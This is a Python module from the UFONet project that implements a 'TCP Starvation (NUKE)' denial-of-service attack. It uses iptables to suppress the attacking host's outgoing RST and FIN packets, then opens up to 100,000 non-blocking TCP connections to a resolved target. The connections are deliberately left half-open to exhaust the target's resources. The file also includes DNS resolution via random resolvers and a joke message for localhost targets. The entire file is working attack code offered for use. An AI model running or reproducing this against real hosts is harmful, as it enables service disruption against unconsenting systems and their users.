#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core._target import target_host_port
import ipaddress
import socket
import subprocess
import sys

# UFONet TCP Starvation (NUKE)

def connect(ip, port):
    """Create a non-blocking TCP connection attempt."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setblocking(False)
    sock.connect_ex((ip, port))
    return sock


def _iptables(rule, ip, port, flag):
    """Run one iptables rule without invoking a shell."""
    command = [
        "iptables",
        flag,
        "OUTPUT",
        "-d",
        str(ip),
        "-p",
        "tcp",
        "--dport",
        str(port),
        "--tcp-flags",
        rule,
        rule,
        "-j",
        "DROP",
    ]
    try:
        result = subprocess.run(
            command,
            shell=False,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=10,
            check=False,
        )
        return result.returncode == 0
    except (OSError, subprocess.SubprocessError):
        return False


def nukeize(ip, port, rounds):
    """Open bounded non-blocking connections and always restore host state."""
    installed_rules = []
    connections = {}
    try:
        parsed_ip = ipaddress.ip_address(ip)
        if parsed_ip.version != 4:
            print("[Error] [AI] [NUKE] Only IPv4 targets are supported -> [Skipping!]")
            return
        if not 1 <= int(port) <= 65535:
            print("[Error] [AI] [NUKE] Invalid target port -> [Skipping!]")
            return
        rounds = max(1, min(int(rounds), 100000))

        if sys.platform.startswith("linux"):
            try:
                import resource
                resource.setrlimit(resource.RLIMIT_NOFILE, (100000, 100000))
            except (ValueError, OSError):
                pass
            if _iptables("RST", ip, port, "-A"):
                installed_rules.append(("RST", ip, port))
            if _iptables("FIN", ip, port, "-A"):
                installed_rules.append(("FIN", ip, port))

        # The connections are deliberately left open: the starvation comes
        # from the accumulated half-open sockets, not from completed
        # handshakes.
        for index in range(rounds):
            try:
                sock = connect(ip, port)
                connections[sock.fileno()] = sock
                print("[Info] [AI] [NUKE] Firing 'nuke' [" + str(index + 1) + "] -> [SHOCKING!]")
            except Exception:
                print("[Error] [AI] [NUKE] Failed to engage with 'nuke' [" + str(index + 1) + "]")
    except Exception:
        print("[Error] [AI] [NUKE] Failing to engage... -> Is still target online? -> [Checking!]")
    finally:
        for sock in list(connections.values()):
            try:
                sock.close()
            except OSError:
                pass
        for rule, rule_ip, rule_port in reversed(installed_rules):
            _iptables(rule, rule_ip, rule_port, "-D")


class NUKE(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] TCP Starvation (NUKE) is ready to fire: [", rounds, "nukes ]")
        target, port = target_host_port(target)
        try:
            ip = socket.gethostbyname(target)
        except Exception:
            try:
                import dns.resolver
                resolver = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers
                resolver.nameservers = random_resolvers(2)
                from urllib.parse import urlparse
                url = urlparse(target)
                answers = resolver.resolve(url.netloc, "A")
                for answer in answers:
                    ip = str(answer)
                    break
            except Exception:
                ip = target
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            print("[Error] [AI] [NUKE] Target did not resolve to a valid IPv4 address -> [Skipping!]")
            return
        if ip == "127.0.0.1":
            print("[Info] [AI] [NUKE] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        nukeize(ip, port, rounds)
